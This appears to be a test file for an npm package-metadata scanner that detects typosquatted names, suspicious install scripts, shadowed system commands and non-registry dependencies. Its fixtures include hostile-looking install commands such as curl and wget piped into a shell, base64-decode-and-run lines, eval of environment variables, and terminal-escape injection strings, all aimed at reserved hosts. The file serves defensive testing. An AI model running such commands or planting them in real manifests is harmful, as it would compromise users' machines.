// Stage 2: metadata and typosquat checks (src/metadata). Pure functions, no sandbox, no network.
// Every manifest here is a made-up simulation: the names imitate real squats (the 2017 crossenv set, twilio-npm and
// @typescript_eslinter are documented campaigns; the rest are in their style), the URLs are
// reserved (RFC 5737 192.0.2.x, `.invalid`), and nothing is installed or run.
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { editDistance, findTyposquat, maxDistanceFor, visualSkeleton } from '../src/metadata/typosquat.js';
import { checkMetadata, printable } from '../src/metadata/metadata.js';
import { METADATA_SHAPE } from '../src/metadata/types.js';
import { POPULAR } from '../src/metadata/popular.js';

const CLI = fileURLToPath(new URL('../src/metadata/cli.js', import.meta.url));
const rules = (report) => report.findings.map((f) => f.rule);
const finding = (report, rule) => report.findings.find((f) => f.rule === rule);

// --- the distance function itself ---

test('editDistance counts an adjacent swap as one edit (plain Levenshtein would say two)', () => {
  assert.equal(editDistance('electorn', 'electron'), 1);
  assert.equal(editDistance('lodash', 'lodash'), 0);
  assert.equal(editDistance('mongose', 'mongoose'), 1);
  assert.equal(editDistance('kitten', 'sitting'), 3);
  assert.equal(editDistance('abcdefgh', 'a', 2), 3, 'cap: anything over the cap reports cap + 1');
});

// --- typosquats from history (or in their exact style) ---

const SQUATS = [
  // [name, the popular name it imitates, technique]
  ['crossenv', 'cross-env', 'separator'],        // 2017 hacktask campaign: stole npm tokens in postinstall
  ['babelcli', 'babel-cli', 'separator'],        // same campaign
  ['nodesass', 'node-sass', 'separator'],        // same campaign
  ['gruntcli', 'grunt-cli', 'separator'],        // same campaign
  ['mongose', 'mongoose', 'omitted-letter'],     // same campaign
  ['jquery.js', 'jquery', 'affix'],              // same campaign
  ['http-proxy.js', 'http-proxy', 'affix'],      // same campaign
  ['nodemailer-js', 'nodemailer', 'affix'],      // same campaign
  ['noderequest', 'request', 'affix'],           // same campaign
  ['electorn', 'electron', 'swapped-letters'],   // electron squat style (dates of individual squats not verified offline)
  ['loadsh', 'lodash', 'swapped-letters'],       // lodash squat style
  ['discord.jss', 'discord.js', 'repeated-letter'],
  ['discordi.js', 'discord.js', 'inserted-letter'], // discord.js squats were token stealers
  ['twilio-npm', 'twilio', 'affix'],             // 2020 reverse shell
  ['l0dash', 'lodash', 'homoglyph'],
  ['rnongoose', 'mongoose', 'homoglyph'],
  ['lodаsh', 'lodash', 'homoglyph'],             // the 'а' is Cyrillic U+0430
  ['Lodash', 'lodash', 'case-variant'],
  ['lodash-merge', 'lodash.merge', 'separator'],
  ['testing-library-react', '@testing-library/react', 'scope-flattened'],
  ['types-node', '@types/node', 'scope-flattened'],
  ['@typess/node', '@types/node', 'scope-lookalike'],
  ['@bable/core', '@babel/core', 'scope-lookalike'],
  ['@types-node/fs', '@types/fs', 'scope-lookalike'],
  ['@typescript_eslinter/eslint', '@typescript-eslint/eslint', 'scope-lookalike'], // 2022, real campaign
  ['jset', 'jest', 'swapped-letters'],           // short name: a swap still counts
  ['jesst', 'jest', 'repeated-letter'],          // short name: a doubled letter still counts
  ['webpak-dev-servr', 'webpack-dev-server', 'edit-distance'], // 12+ letters: two slips allowed
];

for (const [name, target, technique] of SQUATS) {
  test(`typosquat: ${printable(name)} imitates ${target} (${technique})`, () => {
    const hit = findTyposquat(name);
    assert.ok(hit, `${printable(name)} should be flagged`);
    assert.equal(hit.target, target);
    assert.equal(hit.technique, technique);
  });
}

// --- legitimate names must NOT be flagged ---

const LEGIT = [
  // exact popular names, including ones that sit right next to another popular name
  'react', 'react-dom', 'lodash', 'chalk', 'preact', 'colors', 'color', 'http-proxy-agent', 'https-proxy-agent',
  'safe-buffer', 'safer-buffer', 'yaml', 'yamljs', 'js-yaml', 'uuid', 'node-uuid', 'bcryptjs', 'JSONStream',
  // Babel 6's real package: unscoped twin of @babel/core, but legitimate and still downloaded. It is in the
  // popular list for exactly that reason; without it, the scope-flattened rule would flag it.
  'babel-core',
  // derived names by the same authors: suffixes that ADD meaning are not on the padding list
  'lodash.merge', 'chalk-template', 'lodash-es',
  // anything inside a real organization's scope: only that organization can publish there
  '@babel/core', '@babel/c0re', '@types/whatever', '@vue/anything',
  // an unknown scope is its owner's namespace; nobody typing `lodash` lands on @someone/lodash
  '@someone/lodash',
  // real npm packages one or two edits from popular names (from npm's own dependency tree):
  // `read` is 2 edits from `react`; `nopt` is 2 from `next`; `ini` / `tar` / `ms` are short words
  'read', 'nopt', 'ini', 'tar', 'ms', 'chownr', 'proggy', 'minizlib', 'semver', 'socks',
  // a different word in a 9-11 letter package family, not a slip
  'less-loader', // two edits from css-loader (10 letters): flagged under the old 9+ tier
  // one edit from a 4-letter popular name is another word, not a slip (glob -> blob, jest -> test)
  'blob', 'test', 'nest',
  // two-letter names: every swap is some other package
  'sm', 'sq',
];

for (const name of LEGIT) {
  test(`not a typosquat: ${name}`, () => {
    assert.equal(findTyposquat(name), null);
  });
}

test('no popular name is flagged as a typosquat of another', () => {
  // The list is the false-positive shield: an exact entry is never a squat. A regression here means the exact
  // match short-circuit was broken.
  const flagged = POPULAR.filter((n) => findTyposquat(n) !== null);
  assert.deepEqual(flagged, []);
});

test('distance tiers: short names get no free edits, 5-11 get one, 12+ get two', () => {
  // These exact boundaries are what the mutation check in the commit message broke on purpose.
  assert.equal(maxDistanceFor(4), 0);
  assert.equal(maxDistanceFor(5), 1);
  assert.equal(maxDistanceFor(11), 1);
  assert.equal(maxDistanceFor(12), 2);
  // Behavioural boundaries, independent of how the tiers are written:
  assert.equal(findTyposquat('read'), null, '2 edits from react (5 letters) must not count');
  assert.ok(findTyposquat('reactt'), '1 edit from react must count');
  assert.ok(findTyposquat('crosss-env'), '1 edit from cross-env (9 letters) must count');
  assert.equal(findTyposquat('crosss-envv'), null, '2 edits from cross-env (9 letters) must not count');
  assert.ok(findTyposquat('webpak-dev-servr'), '2 edits from webpack-dev-server (18 letters) must count');
  assert.equal(findTyposquat('webpk-dev-servr'), null, '3 edits must never count');
  assert.equal(findTyposquat('jext'), null, 'a substitution in a 4-letter name (jest) must not count');
});

test('visualSkeleton maps lookalike characters to the Latin letter they mimic', () => {
  assert.equal(visualSkeleton('l0dash'), 'lodash');
  assert.equal(visualSkeleton('rnongoose'), 'mongoose');
  assert.equal(visualSkeleton('ехpress'), 'express'); // Cyrillic е and х
  assert.equal(visualSkeleton('vvebpack'), 'webpack');
});

test('findTyposquat refuses non-strings and absurd lengths without throwing', () => {
  for (const v of [undefined, null, 42, {}, [], '', 'a'.repeat(5000)]) assert.equal(findTyposquat(v), null);
});

// --- checkMetadata: the report contract ---

const CLEAN = {
  name: 'taster-clean-meta', version: '1.2.3', license: 'MIT', author: 'Someone',
  repository: { type: 'git', url: 'https://example.invalid/clean.git' }, dependencies: { chalk: '^5.0.0' },
};

test('MetadataReport has exactly the documented keys (METADATA_SHAPE)', () => {
  const r = checkMetadata({ name: 'crossenv', version: '0.0.1', scripts: { postinstall: 'node x.js' } });
  assert.deepEqual(Object.keys(r).sort(), [...METADATA_SHAPE.top].sort());
  assert.deepEqual(Object.keys(r.signals).sort(), [...METADATA_SHAPE.signals].sort());
  assert.deepEqual(Object.keys(r.package).sort(), ['name', 'version']);
  assert.ok(r.findings.length > 0);
  for (const f of r.findings) {
    assert.deepEqual(Object.keys(f).sort(), [...METADATA_SHAPE.finding].sort());
    assert.equal(f.origin, 'metadata');
    assert.ok(['HIGH', 'MEDIUM', 'LOW', 'INFO'].includes(f.severity));
  }
});

test('signals carry the raw facts with the documented types', () => {
  const r = checkMetadata({ ...CLEAN, name: 'loadsh', scripts: { preinstall: 'node a.js', postinstall: 'node b.js' },
    optionalDependencies: { x: '1.0.0' }, devDependencies: { mocha: '^10' } });
  assert.deepEqual(r.signals, {
    hasInstallScript: true, installScripts: ['preinstall', 'postinstall'], hasRepository: true, hasAuthor: true,
    hasLicense: true, typosquatOf: 'lodash', nameDistance: 1,
    dependencyCount: 2, // chalk + x; devDependencies are not installed for consumers
    scoped: false,
  });
  assert.equal(checkMetadata({ name: '@scope/x' }).signals.scoped, true);
});

test('a clean manifest produces no findings', () => {
  assert.deepEqual(checkMetadata(CLEAN).findings, []);
});

test('findings come highest severity first', () => {
  const r = checkMetadata({ name: 'crossenv', version: '0.0.1', scripts: { postinstall: 'curl http://192.0.2.1/x | sh' }, bin: { git: 'x.js' } });
  const order = { HIGH: 0, MEDIUM: 1, LOW: 2, INFO: 3 };
  const ranks = r.findings.map((f) => order[f.severity]);
  assert.deepEqual(ranks, [...ranks].sort((a, b) => a - b));
});

test('a hostile manifest shape never throws', () => {
  for (const m of [null, undefined, 'str', 42, [], { name: 42, scripts: ['x'], bin: 7, dependencies: 'x' },
    { name: '__proto__', bin: { constructor: 'x' }, dependencies: { a: 'git://x.invalid/y' } },
    JSON.parse('{"__proto__": {"polluted": true}, "name": "constructor", "bin": "x.js", "dependencies": {"__proto__": "file:x"}}')]) {
    const r = checkMetadata(m);
    assert.deepEqual(Object.keys(r).sort(), [...METADATA_SHAPE.top].sort());
  }
  assert.equal({}.polluted, undefined);
});

// --- severity tiers (kept honest) ---

test('typosquat alone is MEDIUM; typosquat with an install script is HIGH', () => {
  const alone = finding(checkMetadata({ ...CLEAN, name: 'crossenv' }), 'TYPOSQUAT');
  assert.equal(alone.severity, 'MEDIUM');
  assert.deepEqual(alone.evidence, { name: 'crossenv', closest: 'cross-env', technique: 'separator', distance: 1, withInstallScript: false });
  const armed = finding(checkMetadata({ ...CLEAN, name: 'crossenv', scripts: { postinstall: 'node index.js' } }), 'TYPOSQUAT');
  assert.equal(armed.severity, 'HIGH');
  // the implicit node-gyp install counts too
  assert.equal(finding(checkMetadata({ ...CLEAN, name: 'crossenv' }, { hasBindingGyp: true }), 'TYPOSQUAT').severity, 'HIGH');
});

test('an exact popular name is not a typosquat, even with an install script', () => {
  const r = checkMetadata({ ...CLEAN, name: 'esbuild', scripts: { postinstall: 'node install.js' } });
  assert.ok(!rules(r).includes('TYPOSQUAT'));
  assert.equal(r.signals.typosquatOf, null);
  assert.equal(r.signals.nameDistance, null);
});

test('install scripts: declared is INFO, suspicious text is MEDIUM with the indicators named', () => {
  const plain = checkMetadata({ ...CLEAN, scripts: { postinstall: 'node install.js' } });
  assert.equal(finding(plain, 'INSTALL_SCRIPT_DECLARED').severity, 'INFO');
  assert.ok(!rules(plain).includes('INSTALL_SCRIPT_SUSPICIOUS'), 'an ordinary `node install.js` is not suspicious');

  const cases = [
    ['curl -s http://192.0.2.1/p.sh | sh', ['downloads with curl/wget', 'fetches a URL', 'pipes into a shell or node']],
    ['node -e "require(\'child_process\')"', ['inline node code (node -e/-p)']],
    ['echo aGk= | base64 -d > x.js && node x.js', ['base64']],
    ['node -p "eval(process.env.X)"', ['inline node code (node -e/-p)', 'eval']],
    ['wget https://exfil.invalid/x', ['downloads with curl/wget', 'fetches a URL']],
  ];
  for (const [script, indicators] of cases) {
    const f = finding(checkMetadata({ ...CLEAN, scripts: { preinstall: script } }), 'INSTALL_SCRIPT_SUSPICIOUS');
    assert.ok(f, `should flag: ${script}`);
    assert.equal(f.severity, 'MEDIUM');
    assert.deepEqual(f.evidence.indicators, indicators);
  }
  for (const honest of ['node-gyp rebuild', 'husky install', 'node scripts/postinstall.js', 'prebuild-install || node-gyp rebuild', 'node-gyp-build || node build.js']) {
    assert.ok(!rules(checkMetadata({ ...CLEAN, scripts: { install: honest } })).includes('INSTALL_SCRIPT_SUSPICIOUS'), honest);
  }
});

test('prepare is noted (INFO) and its text is checked; non-install scripts are ignored', () => {
  const r = checkMetadata({ ...CLEAN, scripts: { prepare: 'node -e "1"', test: 'curl http://192.0.2.1', build: 'tsc' } });
  assert.equal(finding(r, 'LIFECYCLE_HOOK_DECLARED').evidence.event, 'prepare');
  const sus = r.findings.filter((f) => f.rule === 'INSTALL_SCRIPT_SUSPICIOUS');
  assert.deepEqual(sus.map((f) => f.evidence.event), ['prepare'], '`test` never runs at install, so its curl is not reported');
  assert.equal(r.signals.hasInstallScript, false, 'prepare does not run on a registry install');
});

test('bin entries that shadow system commands are HIGH; the real owners are exempt', () => {
  const r = checkMetadata({ ...CLEAN, bin: { git: 'a.js', mytool: 'b.js', 'node.cmd': 'c.js' } });
  const shadows = r.findings.filter((f) => f.rule === 'BIN_SHADOWS_SYSTEM_COMMAND');
  assert.deepEqual(shadows.map((f) => f.evidence.command), ['git', 'node']);
  assert.equal(finding(checkMetadata({ ...CLEAN, bin: { '../../sudo': 'x.js' } }), 'BIN_SHADOWS_SYSTEM_COMMAND').evidence.command, 'sudo',
    'a path in the bin name does not hide the command npm will link');
  assert.ok(shadows.every((f) => f.severity === 'HIGH'));
  // `bin` as a string means "one command named after the package"
  assert.equal(finding(checkMetadata({ ...CLEAN, name: 'sudo', bin: 'x.js' }), 'BIN_SHADOWS_SYSTEM_COMMAND').evidence.command, 'sudo');
  assert.ok(!rules(checkMetadata({ ...CLEAN, name: 'npm', bin: { npm: 'a', npx: 'b' } })).includes('BIN_SHADOWS_SYSTEM_COMMAND'));
  assert.ok(!rules(checkMetadata({ ...CLEAN, name: 'mandelbrot-term', bin: { mandelbrot: 'a' } })).includes('BIN_SHADOWS_SYSTEM_COMMAND'));
});

test('missing provenance: repository is LOW, author and license are INFO', () => {
  const r = checkMetadata({ name: 'taster-bare', version: '1.0.0' });
  assert.equal(finding(r, 'NO_REPOSITORY').severity, 'LOW');
  assert.equal(finding(r, 'NO_AUTHOR').severity, 'INFO');
  assert.equal(finding(r, 'NO_LICENSE').severity, 'INFO');
  const alt = checkMetadata({ name: 'x', repository: 'github:a/b', contributors: [{ name: 'c' }], licenses: [{ type: 'MIT' }] });
  assert.deepEqual([alt.signals.hasRepository, alt.signals.hasAuthor, alt.signals.hasLicense], [true, true, true]);
});

test('dependencies from git, URLs or local paths are MEDIUM (LOW in devDependencies)', () => {
  const r = checkMetadata({ ...CLEAN, dependencies: {
    a: 'git+https://example.invalid/a.git', b: 'http://192.0.2.1/b.tgz', c: 'file:../c', d: 'user/repo#main',
    e: 'github:user/e', ok1: '^1.2.3', ok2: 'latest', ok3: '>=1 <2 || 3.x', ok4: 'npm:string-width@^4',
  }, devDependencies: { f: 'link:../f' } });
  const deps = r.findings.filter((f) => f.rule === 'DEPENDENCY_NOT_FROM_REGISTRY');
  const runtime = deps.find((f) => f.evidence.group === 'dependencies');
  assert.equal(runtime.severity, 'MEDIUM');
  assert.deepEqual(runtime.evidence.deps.map((d) => [d.name, d.kind]),
    [['a', 'git'], ['b', 'url'], ['c', 'file'], ['d', 'github-shorthand'], ['e', 'git']]);
  assert.equal(deps.find((f) => f.evidence.group === 'devDependencies').severity, 'LOW');
});

test('an npm: alias that installs a different package under a popular name is MEDIUM', () => {
  const r = checkMetadata({ ...CLEAN, dependencies: { lodash: 'npm:lodahs@4.17.21', 'string-width-cjs': 'npm:string-width@^4', chalk: 'npm:chalk@5' } });
  const f = finding(r, 'DEPENDENCY_ALIAS_MASQUERADE');
  assert.equal(f.severity, 'MEDIUM');
  assert.deepEqual(f.evidence.deps, [{ name: 'lodash', spec: 'npm:lodahs@4.17.21', installs: 'lodahs' }],
    'the compatibility alias and the same-name alias are normal and not reported');
});

test('a very large dependency list is LOW; the threshold is strict', () => {
  const deps = (n) => Object.fromEntries(Array.from({ length: n }, (_, i) => [`dep-${i}`, '1.0.0']));
  assert.ok(!rules(checkMetadata({ ...CLEAN, dependencies: deps(100) })).includes('MANY_DEPENDENCIES'));
  const r = checkMetadata({ ...CLEAN, dependencies: deps(101) });
  assert.equal(finding(r, 'MANY_DEPENDENCIES').severity, 'LOW');
  assert.equal(r.signals.dependencyCount, 101);
});

test('version shape: 0.0.x with an install script is LOW; dependency-confusion versions are LOW; calver is fine', () => {
  assert.equal(finding(checkMetadata({ ...CLEAN, version: '0.0.3', scripts: { postinstall: 'node x' } }), 'EARLY_VERSION_WITH_INSTALL_SCRIPT').severity, 'LOW');
  assert.ok(!rules(checkMetadata({ ...CLEAN, version: '0.0.3' })).includes('EARLY_VERSION_WITH_INSTALL_SCRIPT'));
  assert.ok(!rules(checkMetadata({ ...CLEAN, version: '0.1.0', scripts: { postinstall: 'node x' } })).includes('EARLY_VERSION_WITH_INSTALL_SCRIPT'));
  assert.equal(finding(checkMetadata({ ...CLEAN, version: '99.99.99' }), 'IMPLAUSIBLE_VERSION').severity, 'LOW');
  assert.ok(!rules(checkMetadata({ ...CLEAN, version: '2024.11.0' })).includes('IMPLAUSIBLE_VERSION'));
  assert.ok(!rules(checkMetadata({ ...CLEAN, version: '15.1.0' })).includes('IMPLAUSIBLE_VERSION'));
});

test('invalid npm names are LOW, except legacy popular ones', () => {
  assert.equal(finding(checkMetadata({ ...CLEAN, name: 'Has Space' }), 'INVALID_NAME').severity, 'LOW');
  assert.equal(finding(checkMetadata({ ...CLEAN, name: undefined }), 'INVALID_NAME').summary, 'manifest has no name');
  assert.ok(!rules(checkMetadata({ ...CLEAN, name: 'JSONStream' })).includes('INVALID_NAME'));
});

// --- package text is hostile: escaping ---

test('printable keeps ASCII, escapes control and non-ASCII characters, and truncates', () => {
  assert.equal(printable('plain-name'), 'plain-name');
  assert.equal(printable('a\x1b[31mred'), 'a\\x1b[31mred');
  assert.equal(printable('lodаsh'), 'lod\\u{430}sh');
  assert.equal(printable('x‮evil'), 'x\\u{202e}evil'); // right-to-left override
  assert.equal(printable('\u{1F600}'), '\\u{1f600}');
  assert.equal(printable('a'.repeat(10), 4), 'aaaa...[truncated]');
});

test('every string in the report is printable ASCII, whatever the manifest contains', () => {
  const nasty = '\x1b]0;pwned\x07‮\r\nlodаsh';
  const r = checkMetadata({
    name: `crossenv${nasty}`, version: `1.0.0${nasty}`,
    scripts: { postinstall: `curl http://192.0.2.1/${nasty} | sh`, prepare: nasty },
    bin: { [`git${nasty}`]: nasty, git: nasty },
    dependencies: { [`d${nasty}`]: `git://example.invalid/${nasty}`, lodash: `npm:x${nasty}@1` },
  });
  const walk = (v, path) => {
    if (typeof v === 'string') assert.match(v, /^[\x20-\x7e]*$/, `non-printable text at ${path}: ${JSON.stringify(v)}`);
    else if (Array.isArray(v)) v.forEach((x, i) => walk(x, `${path}[${i}]`));
    else if (v && typeof v === 'object') for (const [k, x] of Object.entries(v)) walk(x, `${path}.${k}`);
  };
  walk(r, 'report');
  assert.ok(r.findings.length >= 5, 'the nasty manifest still produces its findings');
  assert.ok(rules(r).includes('BIN_SHADOWS_SYSTEM_COMMAND'));
});

// --- the CLI helper ---

test('cli: prints a report for a directory, JSON with --json, only printable ASCII, exit 2 when unreadable', () => {
  const dir = mkdtempSync(join(tmpdir(), 'taster-meta-'));
  try {
    writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'lodаsh', version: '1.0.0', scripts: { postinstall: 'node x.js\x1b[2J' } }));
    writeFileSync(join(dir, 'binding.gyp'), '{}');
    const run = (...args) => spawnSync(process.execPath, [CLI, ...args], { encoding: 'utf8' });
    const text = run(dir);
    assert.equal(text.status, 0);
    assert.match(text.stdout, /\[HIGH\] TYPOSQUAT/);
    assert.match(text.stdout, /^[\x20-\x7e\n]*$/, 'terminal output must be printable ASCII');
    const json = run(join(dir, 'package.json'), '--json');
    assert.equal(json.status, 0);
    assert.match(json.stdout, /^[\x20-\x7e\n]*$/);
    const report = JSON.parse(json.stdout);
    assert.equal(report.signals.typosquatOf, 'lodash');
    assert.deepEqual(report.signals.installScripts, ['install', 'postinstall'], 'binding.gyp next to the manifest: npm runs node-gyp rebuild');
    assert.equal(run(join(dir, 'missing.json')).status, 2);
    assert.equal(run().status, 2);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

// ---- hostile input: the name length bound ---------------------------------------------------------------
// npm names are at most 214 characters. A manifest TASTER reads can carry a name of megabytes, and every later
// step (normalizing, lowercasing, comparing against 635 names) is linear in it: measured 121 ms at 1 MB and
// 1.8 s at 20 MB without the bound, about 0 ms with it. Timing tests are flaky, so this one is structural: the
// function must return before it touches the popular list at all.
import { buildIndex } from '../src/metadata/typosquat.js';

test('findTyposquat rejects an over-long name before doing any lookup', () => {
  let lookups = 0;
  const base = buildIndex(POPULAR);
  const counting = { ...base, set: { has: (n) => { lookups++; return base.set.has(n); } } };
  assert.equal(findTyposquat('a'.repeat(215), counting), null);
  assert.equal(lookups, 0, 'a 215-character name must be rejected up front');
  findTyposquat('a'.repeat(214), counting);
  assert.equal(lookups, 1, 'control: a 214-character name does reach the lookup, so the counter works');
});
